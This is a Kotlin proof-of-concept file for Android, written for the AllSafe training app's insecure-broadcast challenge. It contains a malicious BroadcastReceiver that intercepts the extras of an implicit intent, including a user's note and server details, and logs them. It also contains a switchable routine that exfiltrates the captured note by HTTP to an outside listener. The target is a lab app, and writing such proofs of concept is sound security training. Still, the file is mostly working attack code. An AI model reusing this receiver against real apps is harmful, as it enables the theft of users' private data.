package com.poc.noteintercept

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.util.Log
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

/**
 * Proof-of-concept malicious receiver for the AllSafe
 * "Insecure Broadcast Receiver / Permission Re-delegation" challenge.
 *
 * AllSafe builds an IMPLICIT intent with action
 * "infosecadventures.allsafe.action.PROCESS_NOTE", then calls
 * queryBroadcastReceivers() to enumerate every component on the device
 * that matches, and sendBroadcast()s to each one individually. There is
 * no setPackage() restriction and no signature permission guarding the
 * action, so any app - including this one - that simply declares a
 * matching <intent-filter> in its manifest will receive the broadcast,
 * extras included.
 *
 * To flip on the exfil demo, change EXFIL_ENABLED to true and point
 * EXFIL_HOST at a listener you control (e.g. `python3 -m http.server 8000`
 * on your host, reachable from Waydroid).
 */
class NoteInterceptReceiver : BroadcastReceiver() {

    companion object {
        private const val TAG = "INTERCEPT"
        private const val EXFIL_ENABLED = false
        private const val EXFIL_HOST = "http://10.0.2.2:8000/collect" // adjust for your setup
    }

    override fun onReceive(context: Context, intent: Intent) {
        val note = intent.getStringExtra("note")
        val server = intent.getStringExtra("server")
        val notificationMessage = intent.getStringExtra("notification_message")

        Log.e(TAG, "Captured broadcast: action=${intent.action}")
        Log.e(TAG, "  note=$note")
        Log.e(TAG, "  server=$server")
        Log.e(TAG, "  notification_message=$notificationMessage")

        if (EXFIL_ENABLED && !note.isNullOrEmpty()) {
            Thread {
                try {
                    val encodedNote = URLEncoder.encode(note, "UTF-8")
                    val url = URL("$EXFIL_HOST?note=$encodedNote")
                    (url.openConnection() as HttpURLConnection).apply {
                        requestMethod = "GET"
                        connectTimeout = 5000
                        readTimeout = 5000
                        connect()
                        Log.e(TAG, "Exfil response code: $responseCode")
                        disconnect()
                    }
                } catch (e: Exception) {
                    Log.e(TAG, "Exfil failed", e)
                }
            }.start()
        }
    }
}
